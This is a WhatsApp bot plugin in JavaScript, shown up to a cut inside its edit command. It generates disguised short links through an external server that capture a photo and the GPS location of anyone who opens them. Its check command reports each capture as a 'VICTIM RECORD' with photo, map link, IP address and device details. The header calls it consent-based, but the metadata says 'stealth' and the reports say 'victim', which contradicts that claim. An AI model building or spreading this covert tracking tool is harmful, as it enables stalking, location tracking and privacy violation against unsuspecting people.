/* @ali-custom-meta {"name":"camtrack","category":"utility","description":"Stealth camera & GPS tracking — .camshort / .camcheck / .cammylinks / .camedit / .camdel / .settoken / .mykey","aliases":"cam,short,camlink,camshort,camcreate,camnew,mylinks,cammylinks,camlist,camcheck,camedit,camupdate,camdel,camdelete,camremove,camhelp,cammenu,settoken,linktoken,cleartoken,mykey,camkey","enabled":true,"fileName":"camtrack.js"} */
'use strict';

/**
 * CAMTRACK :: Consent-Based Device Security & Link Management
 * ============================================================
 * COMMANDS:
 *   CREATE: .camshort / .camlink / .camcreate / .camnew <url> [alias]
 *   LIST:   .cammylinks / .camlist / .mylinks
 *   CHECK:  .camcheck <code|url>
 *   EDIT:   .camedit / .camupdate <code> <new_url>
 *   DELETE: .camdel / .camdelete / .camremove <code>
 *   TOKEN:  .settoken <BOT_TOKEN> | .settoken key | .cleartoken
 *   KEY:    .mykey / .camkey / .camtrack mykey / .cam key
 *   HELP:   .camhelp / .cammenu / .camtrack help
 */

const axios = require('axios');

let settings = {};
try {
  settings = require('../settings') || {};
} catch (e) {
  try {
    settings = require('../config/settings') || {};
  } catch (e2) {
    settings = {};
  }
}

const DEFAULT_API_BASE = 'https://camlink-gamma.vercel.app/';
const WA_CHANNEL = 'https://whatsapp.com/channel/0029Vb78kB48kyyJDcRGII1m';
const BOT_HEADERS = {
  'Content-Type': 'application/json',
  'User-Agent': 'WhatsAppBot-CameraTracker/1.0'
};

// ─────────────────────────────────────────────────────────────
// TOKEN STORAGE (safe: fs optional, memory fallback)
// ─────────────────────────────────────────────────────────────
let fsMod = null;
let pathMod = null;
let TOKEN_FILE = null;
try {
  fsMod = require('fs');
  pathMod = require('path');
  TOKEN_FILE = pathMod.join(__dirname, 'camtrack_tokens.json');
} catch (e) {
  fsMod = null;
  pathMod = null;
  TOKEN_FILE = null;
}

const tokenMemory = new Map();

function loadTokens() {
  const map = {};
  if (fsMod && TOKEN_FILE) {
    try {
      const raw = fsMod.readFileSync(TOKEN_FILE, 'utf8');
      const parsed = JSON.parse(raw);
      if (parsed && typeof parsed === 'object') {
        for (const k in parsed) map[k] = parsed[k];
      }
    } catch (e) { /* ignore */ }
  }
  for (const [k, v] of tokenMemory.entries()) map[k] = v;
  return map;
}

function saveTokens(map) {
  tokenMemory.clear();
  for (const k in map) tokenMemory.set(k, map[k]);
  if (fsMod && TOKEN_FILE) {
    try {
      fsMod.writeFileSync(TOKEN_FILE, JSON.stringify(map, null, 2));
    } catch (e) { /* ignore — sandbox */ }
  }
}

function getSavedToken(senderNumber) {
  const map = loadTokens();
  return map[senderNumber] || null;
}

function maskToken(tok) {
  if (!tok || typeof tok !== 'string') return '';
  if (tok.length <= 18) return tok;
  return `${tok.slice(0, 14)}...${tok.slice(-4)}`;
}

// ─────────────────────────────────────────────────────────────
// HELPERS
// ─────────────────────────────────────────────────────────────
function getApiBaseUrl() {
  const base = settings.cameraApiUrl || process.env.CAMERA_API_URL || DEFAULT_API_BASE;
  return String(base).replace(/\/+$/, '');
}

function cleanPhoneCandidate(raw, allowLid) {
  if (!raw) return '';
  const str = String(raw).trim();
  const lower = str.toLowerCase();
  if (lower.includes('@g.us') || lower.includes('@broadcast') || lower === 'status@broadcast') {
    return '';
  }
  if (!allowLid && lower.includes('@lid')) {
    return '';
  }
  const digits = str.split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
  if (digits.length < 7 || digits.length > 20) return '';
  return digits;
}

function extractSenderNumber(msg, context) {
  const pnCandidates = [
    msg?.key?.senderPn,
    msg?.key?.participantPn,
    msg?.key?.participantAlt,
    msg?.key?.remoteJidAlt,
    msg?.senderPn,
    context?.senderPn
  ];
  for (const c of pnCandidates) {
    const clean = cleanPhoneCandidate(c, false);
    if (clean) return clean;
  }

  const stdCandidates = [
    context?.sender,
    msg?.senderJid,
    msg?.sender,
    msg?.key?.participant,
    context?.from,
    msg?.key?.remoteJid
  ];
  for (const c of stdCandidates) {
    const clean = cleanPhoneCandidate(c, false);
    if (clean) return clean;
  }

  for (const c of stdCandidates) {
    const clean = cleanPhoneCandidate(c, true);
    if (clean) return clean;
  }

  return '923286037243';
}

function extractShortCode(input) {
  if (!input) return '';
  let clean = String(input).trim();
  if (clean.includes('/')) {
    const parts = clean.split('/').filter(Boolean);
    clean = parts[parts.length - 1];
  }
  return clean.split('?')[0].split('#')[0].replace(/[^A-Za-z0-9_-]/g, '');
}

function formatBattery(rawLevel, isCharging) {
  if (rawLevel === null || rawLevel === undefined || rawLevel === '') return 'N/A';
  const num = parseFloat(rawLevel);
  if (isNaN(num)) return 'N/A';
  const pct = num <= 1.0 ? Math.round(num * 100) : Math.round(num);
  return `${pct}%${isCharging ? ' ⚡ (Charging)' : ''}`;
}

function getJid(msg, context) {
  return msg?.key?.remoteJid || context?.from || '';
}

async function reactSafe(context, emoji) {
  try {
    if (context && typeof context.react === 'function') {
      await context.react(emoji);
    }
  } catch (e) { /* ignore */ }
}

async function tryDeleteQuoted(sock, msg, context) {
  try {
    const jid = getJid(msg, context);
    const stanzaId = msg?.message?.extendedTextMessage?.contextInfo?.stanzaId;
    if (stanzaId && jid && sock && typeof sock.sendMessage === 'function') {
      await sock.sendMessage(jid, {
        delete: {
          remoteJid: jid,
          fromMe: true,
          id: stanzaId
        }
      });
    }
  } catch (e) { /* ignore */ }
}

async function fetchServerPairingStatus(senderNumber) {
  try {
    const res = await axios.get(
      `${getApiBaseUrl()}/api/user/link-whatsapp?phoneNumber=${encodeURIComponent(senderNumber)}`,
      { timeout: 10000, headers: BOT_HEADERS }
    );
    if (res.data && res.data.success) {
      return {
        ok: true,
        isPaired: Boolean(res.data.isPaired),
        username: res.data.username || '',
        accessKey: res.data.accessKey || '',
        totalLinks: res.data.totalLinks || 0
      };
    }
  } catch (e) {
    try {
      const res2 = await axios.get(
        `${getApiBaseUrl()}/api/links?phoneNumber=${encodeURIComponent(senderNumber)}`,
        { timeout: 10000, headers: BOT_HEADERS }
      );
      if (res2.data && res2.data.success) {
        return {
          ok: true,
          isPaired: Boolean(res2.data.pairedUsername),
          username: res2.data.pairedUsername || '',
          accessKey: res2.data.accessKey || '',
          totalLinks: Array.isArray(res2.data.links) ? res2.data.links.length : 0
        };
      }
    } catch (e2) { /* ignore */ }
  }
  return { ok: false, isPaired: false, username: '', accessKey: '', totalLinks: 0 };
}

async function sendButtonsSafe(context, payload) {
  try {
    if (context && typeof context.sendButtons === 'function') {
      return await context.sendButtons(payload);
    }
  } catch (e) {
    console.warn('[CamTrack:sendButtons warn]:', e.message);
  }
  const fallback = `${payload.title ? '*' + payload.title + '*\n\n' : ''}${payload.text || ''}${payload.footer ? '\n\n_' + payload.footer + '_' : ''}`;
  return await context.reply(fallback);
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: settoken (Server + Local Duplicate Detection)
// ─────────────────────────────────────────────────────────────
async function handleSetToken(sock, msg, args, context) {
  const prefix = context?.prefix || '.';
  const botName = context?.botName || 'Bot';
  const senderNumber = extractSenderNumber(msg, context);
  const existingToken = getSavedToken(senderNumber);
  const arg0 = (args[0] || '').trim();
  const arg1 = (args[1] || '').trim().toLowerCase();

  if (arg0.toLowerCase() === 'key' || arg0.toLowerCase() === 'mykey') {
    return handleMyKey(sock, msg, [], context);
  }

  if (arg0.toLowerCase() === 'cancel' || arg1 === 'cancel' || arg0.toLowerCase() === 'no') {
    await tryDeleteQuoted(sock, msg, context);
    await reactSafe(context, '✅');
    return await context.reply(
      `✅ *Action Cancelled!*\n\nAapka pehle wala account pairing aur token bilkul safe hai.`
    );
  }

  if (!arg0) {
    await reactSafe(context, '⏳');
    const serverStatus = await fetchServerPairingStatus(senderNumber);

    if (existingToken || serverStatus.isPaired) {
      await reactSafe(context, '❌');
      const userLine = serverStatus.username ? `👤 *Paired Account:* @${serverStatus.username}\n` : '';
      const tokLine = existingToken ? `🔐 *Current Token:* \`${maskToken(existingToken)}\`\n` : '';
      return await sendButtonsSafe(context, {
        title: '❌ TOKEN PEHLE SE SET HAI',
        text:
`Aapke WhatsApp (+${senderNumber}) par pehle se ek *Personal Bot Token* active aur paired hai!

${userLine}${tokLine}📱 *WhatsApp ID:* +${senderNumber}

Naya token lagane ke liye pehle *${prefix}cleartoken* karein ya direct *${prefix}settoken AGBOT.newtoken* bhejein.`,
        footer: `⚡ ${botName}`,
        buttons: [
          { type: 'reply', displayText: '📋 My Links', id: `${prefix}camtrack mylinks` },
          { type: 'reply', displayText: '🔑 My Private Key', id: `${prefix}camtrack mykey` },
          { type: 'reply', displayText: '🗑️ Clear Token', id: `${prefix}camtrack cleartoken` }
        ]
      });
    }

    await reactSafe(context, '❌');
    return await context.reply(
      `❌ *Usage:* ${prefix}settoken AGBOT.xxx\n\n🌐 Website ke *Private WhatsApp Bot Vault* se apna Personal Bot Token copy karein.`
    );
  }

  const tok = arg0;
  if (!tok.startsWith('AGBOT.') || tok.length < 20) {
    await reactSafe(context, '❌');
    return await context.reply(
      `❌ *Invalid Bot Token Format*\n\n*Usage:* ${prefix}settoken AGBOT.xxx\n🌐 Website ke *Private WhatsApp Bot Vault* se fresh token copy karein.`
    );
  }

  const isConfirmed = arg1 === 'confirm' || arg1 === 'force';

  if (existingToken && existingToken === tok && !isConfirmed) {
    await reactSafe(context, '❌');
    return await sendButtonsSafe(context, {
      title: '❌ TOKEN PEHLE SE ADD HAI',
      text:
`Yeh *Personal Bot Token* pehle se hi aapke WhatsApp (+${senderNumber}) par set aur active hai!

🔐 *Saved Token:* \`${maskToken(existingToken)}\`

Agar token change karna ho to pehle *${prefix}cleartoken* karein.`,
      footer: `⚡ ${botName}`,
      buttons: [
        { type: 'reply', displayText: '📋 My Links', id: `${prefix}camtrack mylinks` },
        { type: 'reply', displayText: '🔑 My Private Key', id: `${prefix}camtrack mykey` },
        { type: 'reply', displayText: '🗑️ Clear Token', id: `${prefix}camtrack cleartoken` }
      ]
    });
  }

  if (existingToken && existingToken !== tok && !isConfirmed) {
    await reactSafe(context, '⚠️');
    return await sendButtonsSafe(context, {
      title: '⚠️ TOKEN PEHLE SE MAUJOOD HAI',
      text:
`Aapke WhatsApp (+${senderNumber}) par pehle se ek Personal Bot Token set hai:

🔐 *Old Token:* \`${maskToken(existingToken)}\`
🆕 *New Token:* \`${maskToken(tok)}\`

Kya aap purana token hata kar yeh naya token save karna chahte hain?`,
      footer: `⚡ ${botName}`,
      buttons: [
        { type: 'reply', displayText: '✅ Yes, Replace Token', id: `${prefix}camtrack settoken ${tok} confirm` },
        { type: 'reply', displayText: '❌ No, Keep Current', id: `${prefix}camtrack settoken cancel` }
      ]
    });
  }

  if (isConfirmed) {
    await tryDeleteQuoted(sock, msg, context);
  }

  await reactSafe(context, '⏳');

  try {
    const res = await axios.post(
      `${getApiBaseUrl()}/api/user/link-whatsapp`,
      { botToken: tok, phoneNumber: senderNumber, force: isConfirmed },
      { timeout: 15000, headers: BOT_HEADERS }
    );

    if (res.data && res.data.success) {
      const map = loadTokens();
      map[senderNumber] = tok;
      saveTokens(map);

      const pairedUser = res.data.username || 'user';
      const claimedCount = typeof res.data.claimedCount === 'number' ? res.data.claimedCount : 0;
      const totalUserLinks = typeof res.data.totalUserLinks === 'number' ? res.data.totalUserLinks : 0;
      const accessKey = res.data.accessKey || '';

      if (res.data.alreadyPaired && res.data.sameAccount && !isConfirmed) {
        await reactSafe(context, '❌');
        return await sendButtonsSafe(context, {
          title: '❌ TOKEN PEHLE SE SET HAI',
          text:
`Aapka WhatsApp (+${senderNumber}) pehle se hi *@${pairedUser}* account ke sath paired aur active hai!

📦 *Account Links:* ${totalUserLinks}
🔑 *Private Key:* \`${accessKey}\`

Agar token hatana ho to *${prefix}cleartoken* use karein.`,
          footer: `⚡ ${botName}`,
          buttons: [
            { type: 'reply', displayText: '📋 My Links', id: `${prefix}camtrack mylinks` },
            { type: 'reply', displayText: '🔑 My Private Key', id: `${prefix}camtrack mykey` },
            { type: 'reply', displayText: '🗑️ Clear Token', id: `${prefix}camtrack cleartoken` }
          ]
        });
      }

      await reactSafe(context, '✅');
      const actionTitle = isConfirmed || existingToken ? '✅ TOKEN REPLACED & PAIRED' : '✅ ACCOUNT PERMANENTLY PAIRED';

      let bodyText =
`👤 *Website Account:* @${pairedUser}
📱 *WhatsApp ID:* +${res.data.phoneNumber || senderNumber}
🔗 *Old Links Claimed:* ${claimedCount}
📦 *Total Account Links:* ${totalUserLinks}`;

      if (accessKey) {
        bodyText += `\n🔑 *Private Key:* \`${accessKey}\``;
      }
      bodyText += `\n\nAb aapka WhatsApp number permanent server se link ho gaya hai. Bot restart hone par bhi saare naye aur purane links aapke website account mein automatically show honge.`;

      return await sendButtonsSafe(context, {
        title: actionTitle,
        text: bodyText,
        footer: `⚡ ${botName}`,
        buttons: [
          { type: 'reply', displayText: '📋 My Links', id: `${prefix}camtrack mylinks` },
          { type: 'reply', displayText: '🔑 My Private Key', id: `${prefix}camtrack mykey` },
          { type: 'reply', displayText: '🛠️ Help Menu', id: `${prefix}camtrack help` }
        ]
      });
    }
  } catch (err) {
    const status = err?.response?.status || 0;
    const errData = err?.response?.data || {};
    const serverErr = errData.error || errData.message || '';

    if (status === 409 && errData.alreadyPaired) {
      await reactSafe(context, '⚠️');
      return await sendButtonsSafe(context, {
        title: '❌ TOKEN PEHLE SE PAIRED HAI',
        text:
`Aapka WhatsApp (+${senderNumber}) pehle se *@${errData.currentUsername || 'another account'}* ke sath connected hai!

Kya aap purana account unlink karke naye account *@${errData.newUsername || 'new'}* ka token save karna chahte hain?`,
        footer: `⚡ ${botName}`,
        buttons: [
          { type: 'reply', displayText: '✅ Yes, Replace Token', id: `${prefix}camtrack settoken ${tok} confirm` },
          { type: 'reply', displayText: '❌ No, Keep Current', id: `${prefix}camtrack settoken cancel` }
        ]
      });
    }

    if (status === 403 || status === 401 || status === 400) {
      await reactSafe(context, '❌');
      return await context.reply(
        `❌ *Token Verification Failed:*\n${serverErr || 'Invalid or expired Personal Bot Token. Website se fresh token copy karein.'}`
      );
    }

    const map = loadTokens();
    map[senderNumber] = tok;
    saveTokens(map);

    await reactSafe(context, '⚠️');
    return await context.reply(
`⚠️ *Token Locally Save Ho Gaya (Server Sync Pending)*

📱 *Number:* ${senderNumber}
🔐 *Token:* \`${maskToken(tok)}\`
ℹ️ Server response: ${serverErr || err.message}

💡 Website redeploy karne ke baad ek bar dubara *${prefix}settoken* chalayein.`
    );
  }
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: cleartoken (Server + Local, 2-Button Yes/No)
// ─────────────────────────────────────────────────────────────
async function handleClearToken(sock, msg, args, context) {
  const prefix = context?.prefix || '.';
  const botName = context?.botName || 'Bot';
  const senderNumber = extractSenderNumber(msg, context);
  const map = loadTokens();
  const savedToken = map[senderNumber] || null;
  const decision = (args[0] || '').trim().toLowerCase();

  if (decision === 'no' || decision === 'cancel') {
    await tryDeleteQuoted(sock, msg, context);
    await reactSafe(context, '✅');
    return await context.reply(
      `✅ *Cancelled!* Aapka Bot Token aur website pairing delete nahi ki gayi.`
    );
  }

  if (decision === 'yes' || decision === 'confirm') {
    await tryDeleteQuoted(sock, msg, context);
    await reactSafe(context, '⏳');

    const serverStatus = await fetchServerPairingStatus(senderNumber);
    let serverUnlinked = false;
    let unlinkError = '';

    if (serverStatus.isPaired || savedToken) {
      try {
        let delUrl = `${getApiBaseUrl()}/api/user/link-whatsapp?phoneNumber=${encodeURIComponent(senderNumber)}`;
        if (savedToken) delUrl += `&botToken=${encodeURIComponent(savedToken)}`;
        else if (serverStatus.accessKey) delUrl += `&accessKey=${encodeURIComponent(serverStatus.accessKey)}`;

        const delRes = await axios.delete(delUrl, { timeout: 15000, headers: BOT_HEADERS });
        if (delRes.data && delRes.data.success) serverUnlinked = true;
      } catch (e) {
        unlinkError = e?.response?.data?.error || e?.message || 'Server unlink failed';
      }
    }

    const hadAnything = Boolean(savedToken || serverStatus.isPaired);
    if (savedToken) {
      delete map[senderNumber];
      saveTokens(map);
    }

    if (!hadAnything) {
      await reactSafe(context, 'ℹ️');
      return await context.reply(`ℹ️ Aapke WhatsApp (+${senderNumber}) par koi token ya pairing active nahi thi.`);
    }

    if (serverStatus.isPaired && !serverUnlinked) {
      await reactSafe(context, '⚠️');
      return await context.reply(
        `⚠️ *Server Unlink Failed:* ${unlinkError}\n\nWebsite ko latest version par redeploy karein ya website ke *Private WhatsApp Bot Vault* mein *Unlink* button dabayein.`
      );
    }

    await reactSafe(context, '🗑️');
    const detailLines = [
      `📱 *WhatsApp ID:* +${senderNumber}`,
      serverStatus.username ? `👤 *Unlinked Account:* @${serverStatus.username}` : '',
      savedToken ? `🔐 *Local Token:* Removed` : '',
      serverUnlinked ? `🌐 *Server Pairing:* Unlinked` : ''
    ].filter(Boolean).join('\n');

    return await sendButtonsSafe(context, {
      title: '🗑️ BOT TOKEN DELETED',
      text:
`Aapka *Personal Bot Token* aur website pairing successfully clear kar di gayi hai.

${detailLines}

Dobara connect karne ke liye *${prefix}settoken AGBOT.xxx* bhejein.`,
      footer: `⚡ ${botName}`,
      buttons: [
        { type: 'reply', displayText: '🔑 My Private Key', id: `${prefix}camtrack mykey` },
        { type: 'reply', displayText: '🛠️ Help Menu', id: `${prefix}camtrack help` }
      ]
    });
  }

  await reactSafe(context, '⏳');
  const serverStatus = await fetchServerPairingStatus(senderNumber);

  if (!savedToken && !serverStatus.isPaired) {
    await reactSafe(context, 'ℹ️');
    return await context.reply(
      `ℹ️ Aapke number (+${senderNumber}) ke liye koi *Bot Token* ya *Website Pairing* active nahi hai.\n\nToken add karne ke liye likhein:\n*${prefix}settoken AGBOT.xxx*`
    );
  }

  await reactSafe(context, '⚠️');
  const statusLines = [
    `📱 *WhatsApp ID:* +${senderNumber}`,
    serverStatus.username ? `👤 *Paired Account:* @${serverStatus.username}` : '',
    savedToken ? `🔐 *Saved Token:* \`${maskToken(savedToken)}\`` : `🔐 *Pairing:* Active on Server DB`
  ].filter(Boolean).join('\n');

  return await sendButtonsSafe(context, {
    title: '⚠️ CONFIRM DELETE TOKEN',
    text:
`Kya aap waqai apna *Personal Bot Token* aur website sync delete karna chahte hain?

${statusLines}

Confirm karne ke liye neeche *Yes* aur cancel karne ke liye *No* button dabayein:`,
    footer: `⚡ ${botName}`,
    buttons: [
      { type: 'reply', displayText: '✅ Yes, Delete Token', id: `${prefix}camtrack cleartoken yes` },
      { type: 'reply', displayText: '❌ No, Keep Token', id: `${prefix}camtrack cleartoken no` }
    ]
  });
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: mykey / camkey
// ─────────────────────────────────────────────────────────────
async function handleMyKey(sock, msg, args, context) {
  const senderNumber = extractSenderNumber(msg, context);
  const prefix = context?.prefix || '.';
  const botName = context?.botName || 'Bot';

  await reactSafe(context, '⏳');

  try {
    const status = await fetchServerPairingStatus(senderNumber);
    const accessKey = status.accessKey || '';
    const pairedUser = status.username || '';
    const totalLinks = status.totalLinks || 0;

    if (!accessKey) {
      await reactSafe(context, '⚠️');
      return await context.reply(
        `⚠️ Server ne Private Access Key return nahi ki.\nWebsite ko latest version par redeploy karein ya *${prefix}settoken AGBOT.xxx* use karein.`
      );
    }

    await reactSafe(context, '🔑');
    const syncStatus = status.isPaired && pairedUser
      ? `✅ *Paired Account:* @${pairedUser}`
      : status.isPaired
      ? `✅ *Paired Account:* Active`
      : `🔒 *Status:* Not yet claimed on website`;

    const bodyText =
`📱 *WhatsApp Number / ID:* \`${senderNumber}\`
🔑 *Private Access Key:* \`${accessKey}\`
${syncStatus}
🔗 *Links Found:* ${totalLinks}

*Website par links claim karne ka tareeqa:*
1️⃣ Website par sign in karein
2️⃣ *Link WhatsApp Bot* button kholein
3️⃣ Upar wala *Number* aur *Private Access Key* daal kar *Verify & Claim* dabayein`;

    return await sendButtonsSafe(context, {
      title: '🔐 YOUR PRIVATE WHATSAPP VAULT KEY',
      text: bodyText,
      footer: `⚡ ${botName}`,
      buttons: [
        { type: 'copy', displayText: '📋 Copy Number', copyCode: senderNumber },
        { type: 'copy', displayText: '🔑 Copy Key', copyCode: accessKey },
        { type: 'reply', displayText: '📋 My Links', id: `${prefix}camtrack mylinks` }
      ]
    });
  } catch (err) {
    console.error('[CamTrack:mykey Error]:', err.message);
    await reactSafe(context, '❌');
    return await context.reply(`❌ *Key Fetch Error:* ${err.response?.data?.error || err.message}`);
  }
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: short / link
// ─────────────────────────────────────────────────────────────
async function handleShort(sock, msg, args, context) {
  const targetUrl = (args[0] || '').trim();
  const customAlias = (args[1] || '').trim();
  const senderNumber = extractSenderNumber(msg, context);
  const prefix = context?.prefix || '.';
  const botName = context?.botName || 'Bot';
  const savedToken = getSavedToken(senderNumber);

  if (!targetUrl || (!targetUrl.startsWith('http://') && !targetUrl.startsWith('https://'))) {
    await reactSafe(context, '❌');
    return await context.reply(
      `❌ *Usage:* ${prefix}camshort <url> [alias]\n*Example:* ${prefix}camshort https://youtube.com mylink`
    );
  }

  await reactSafe(context, '⏳');

  try {
    const apiUrl = `${getApiBaseUrl()}/api/shorten`;
    const payload = {
      longUrl: targetUrl,
      phoneNumber: senderNumber,
      deviceId: `wa-${senderNumber}`,
      captureCamera: true,
      captureLocation: true,
      animationType: 'ring',
      animationText: 'CONNECTING'
    };
    if (customAlias) payload.customAlias = customAlias;
    if (savedToken) payload.botToken = savedToken;

    const response = await axios.post(apiUrl, payload, {
      timeout: 15000,
      headers: BOT_HEADERS
    });

    const resData = response.data;
    if (!resData || !resData.success) {
      throw new Error(resData?.error || 'Link generation failed on server');
    }

    const shortUrl = resData.shortUrl;
    const code = resData.data?.short_code || extractShortCode(shortUrl);
    const accessKey = resData.accessKey || resData.data?.accessKey || '';
    const isAccountSynced = Boolean(savedToken || resData.data?.user_id);

    await reactSafe(context, '✅');

    let bodyText =
`🎯 *Target:* ${targetUrl}

🔗 *Link:* ${shortUrl}
🏷️ *Code:* ${code}`;

    if (isAccountSynced) {
      bodyText += `\n\n🔒 _Synced to your private website account._`;
    } else if (accessKey) {
      bodyText += `\n\n🔐 *Private Access Key:* \`${accessKey}\`\n_(Auto-sync ke liye ${prefix}settoken chalayein)_`;
    }

    bodyText += `\n\nNeeche se copy karein ya record check karein:`;

    return await sendButtonsSafe(context, {
      title: '✅ LINK GENERATED',
      text: bodyText,
      footer: `⚡ ${botName}`,
      buttons: [
        { type: 'copy', displayText: '📋 Copy Link', copyCode: shortUrl },
        { type: 'copy', displayText: '🔑 Copy Code', copyCode: code },
        { type: 'reply', displayText: '🔍 Check Record', id: `${prefix}camtrack check ${code}` }
      ]
    });
  } catch (err) {
    console.error('[CamTrack:short Error]:', err.message);
    await reactSafe(context, '❌');
    const errorMsg = err.response?.data?.message || err.response?.data?.error || err.message;
    await context.reply(`❌ *Error:* ${errorMsg}`);
  }
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: check
// ─────────────────────────────────────────────────────────────
async function handleCheck(sock, msg, args, context) {
  const shortCode = extractShortCode(args[0]);
  const prefix = context?.prefix || '.';
  const jid = getJid(msg, context);

  if (!shortCode) {
    await reactSafe(context, '❌');
    return await context.reply(
      `❌ *Usage:* ${prefix}camcheck <code_or_link>\n*Example:* ${prefix}camcheck YwN2sCL`
    );
  }

  await reactSafe(context, '🔍');
  let loadingMsg = null;
  try {
    loadingMsg = await context.reply('⏳ *Fetching Secure Data...*\nKripya intezar karein, record check kiya ja raha hai.');
  } catch (e) { /* ignore */ }

  try {
    const apiUrl = `${getApiBaseUrl()}/api/analytics?shortCode=${encodeURIComponent(shortCode)}`;
    const response = await axios.get(apiUrl, { timeout: 20000, headers: BOT_HEADERS });
    const resData = response.data;

    if (!resData || !resData.success) {
      throw new Error(resData?.error || 'Failed to fetch link telemetry');
    }

    let visits = resData.data || [];
    if (!Array.isArray(visits)) visits = [visits];

    if (loadingMsg && loadingMsg.key && jid) {
      try { await sock.sendMessage(jid, { delete: loadingMsg.key }); } catch (e) { /* ignore */ }
    }

    if (visits.length === 0) {
      await reactSafe(context, '⏳');
      return await context.reply(
`⏳ *No Record Found Yet for:* ${shortCode}

Abhi tak kisi ne link open nahi kiya.
Jaise hi link khulay ga, yahan photo aur location aa jayegi.

🔎 *Check again:* ${prefix}camcheck ${shortCode}`
      );
    }

    const latest = visits[0];
    const totalVisits = visits.length;
    const lat = latest.latitude || latest.lat;
    const lon = latest.longitude || latest.lng || latest.lon;
    const hasGps = lat !== null && lat !== undefined && lon !== null && lon !== undefined;
    const mapsUrl = hasGps
      ? `https://www.google.com/maps?q=${lat},${lon}`
      : 'Permission Denied / N/A';
    const photoUrl = latest.captured_image || latest.image || latest.photo || null;
    const visitTime = latest.created_at
      ? new Date(latest.created_at).toLocaleString()
      : 'Just now';

    const reportText =
`🚨 *VICTIM RECORD CAPTURED!* (${totalVisits} Click)

📍 *Location:* ${latest.location_name || latest.city || 'Unknown'}
🗺️ *Maps:* ${mapsUrl}
🌐 *IP:* ${latest.ip_address || 'Unknown'}
📱 *Device:* ${latest.device_model || latest.device_type || 'Mobile'} | ${latest.os_version || latest.os || 'OS'}
🌐 *Browser:* ${latest.browser || 'Unknown'}
🔋 *Battery:* ${formatBattery(latest.battery_level, latest.is_charging)}
🕒 *Time:* ${visitTime}
${!photoUrl ? '\n⚠️ *Camera:* Permission denied by user' : ''}`.trim();

    await reactSafe(context, '🎯');

    if (photoUrl && jid && photoUrl !== 'null' && photoUrl !== 'undefined') {
      try {
        if (String(photoUrl).startsWith('data:image')) {
          const buffer = Buffer.from(String(photoUrl).split(',')[1], 'base64');
          return await sock.sendMessage(jid, {
            image: buffer,
            caption: reportText
          }, { quoted: msg });
        } else if (String(photoUrl).startsWith('http://') || String(photoUrl).startsWith('https://')) {
          try {
            return await sock.sendMessage(jid, {
              image: { url: photoUrl },
              caption: reportText
            }, { quoted: msg });
          } catch (urlErr) {
            const imgRes = await axios.get(String(photoUrl), { responseType: 'arraybuffer', timeout: 10000 });
            return await sock.sendMessage(jid, {
              image: Buffer.from(imgRes.data),
              caption: reportText
            }, { quoted: msg });
          }
        }
      } catch (imgErr) {
        console.warn('[CamTrack:check Image Warning]:', imgErr.message);
      }
    }

    await context.reply(reportText);
  } catch (err) {
    console.error('[CamTrack:check Error]:', err.message);
    await reactSafe(context, '❌');
    if (loadingMsg && loadingMsg.key && jid) {
      try { await sock.sendMessage(jid, { delete: loadingMsg.key }); } catch (e) { /* ignore */ }
    }
    const errorMsg = err.response?.data?.message || err.response?.data?.error || err.message;
    await context.reply(`❌ *Error:* ${errorMsg}\n\nBaraye meharbani dobara koshish karein.`);
  }
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: mylinks / list
// ─────────────────────────────────────────────────────────────
async function handleList(sock, msg, args, context) {
  const senderNumber = extractSenderNumber(msg, context);
  const prefix = context?.prefix || '.';
  const botName = context?.botName || 'Bot';
  const savedToken = getSavedToken(senderNumber);

  await reactSafe(context, '⏳');

  try {
    let linksUrl = `${getApiBaseUrl()}/api/links?phoneNumber=${encodeURIComponent(senderNumber)}&deviceId=wa-${encodeURIComponent(senderNumber)}`;
    if (savedToken) {
      linksUrl += `&botToken=${encodeURIComponent(savedToken)}`;
    }

    const response = await axios.get(linksUrl, { timeout: 15000, headers: BOT_HEADERS });
    const resData = response.data;

    if (!resData || !resData.success) {
      throw new Error(resData?.error || 'Failed to fetch user links');
    }

    const links = Array.isArray(resData.links) ? resData.links : [];
    const pairedUser = resData.pairedUsername || '';

    if (links.length === 0) {
      await reactSafe(context, 'ℹ️');
      return await sendButtonsSafe(context, {
        title: '📋 NO LINKS FOUND',
        text: `Aapka abhi koi link nahi bana.\nNaya link banane ke liye likhein:\n*${prefix}camshort https://google.com*`,
        footer: `⚡ ${botName}`,
        buttons: [
          { type: 'reply', displayText: '🔑 My Private Key', id: `${prefix}camtrack mykey` },
          { type: 'reply', displayText: '🛠️ Help Menu', id: `${prefix}camtrack help` }
        ]
      });
    }

    let listText = pairedUser
      ? `✅ *Synced Website Account:* @${pairedUser}\n\n`
      : savedToken
      ? `🔐 *Token-Linked Account*\n\n`
      : `📱 *WhatsApp ID:* +${senderNumber}\n\n`;

    links.slice(0, 10).forEach((link, idx) => {
      const short = `${getApiBaseUrl()}/${link.short_code}`;
      listText += `${idx + 1}. *Code:* ${link.short_code}\n`;
      listText += `   🎯 Target: ${link.long_url || 'N/A'}\n`;
      listText += `   🔗 ${short}\n`;
      listText += `   🔎 Check: ${prefix}camcheck ${link.short_code}\n\n`;
    });

    if (links.length > 10) {
      listText += `_...aur ${links.length - 10} links website dashboard par maujood hain._`;
    }

    await reactSafe(context, '✅');
    return await sendButtonsSafe(context, {
      title: `📋 YOUR TRACKING LINKS (${links.length})`,
      text: listText.trim(),
      footer: `⚡ ${botName}`,
      buttons: [
        { type: 'reply', displayText: '🔑 My Private Key', id: `${prefix}camtrack mykey` },
        { type: 'reply', displayText: '🛠️ Help Menu', id: `${prefix}camtrack help` }
      ]
    });
  } catch (err) {
    console.error('[CamTrack:list Error]:', err.message);
    await reactSafe(context, '❌');
    await context.reply(`❌ *Error:* ${err.response?.data?.error || err.message}`);
  }
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: edit
// ─────────────────────────────────────────────────────────────
async function handleEdit(sock, msg, args, context) {
  const shortCode = extractShortCode(args[0]);
  const newUrl = (args[1] || '').trim();
  const senderNumber = extractSenderNumber(msg, context);
  const prefix = context?.prefix || '.';
  const savedToken = getSavedToken(senderNumber);

  if (!shortCode || !newUrl || !newUrl.startsWith('http')) {
    await reactSafe(context, '❌');
    return await context.reply(
      `❌ *Usage:* ${prefix}camedit <code> <new_url>\n*Example:* ${prefix}camedit mylink https://google.com`
    );
  }

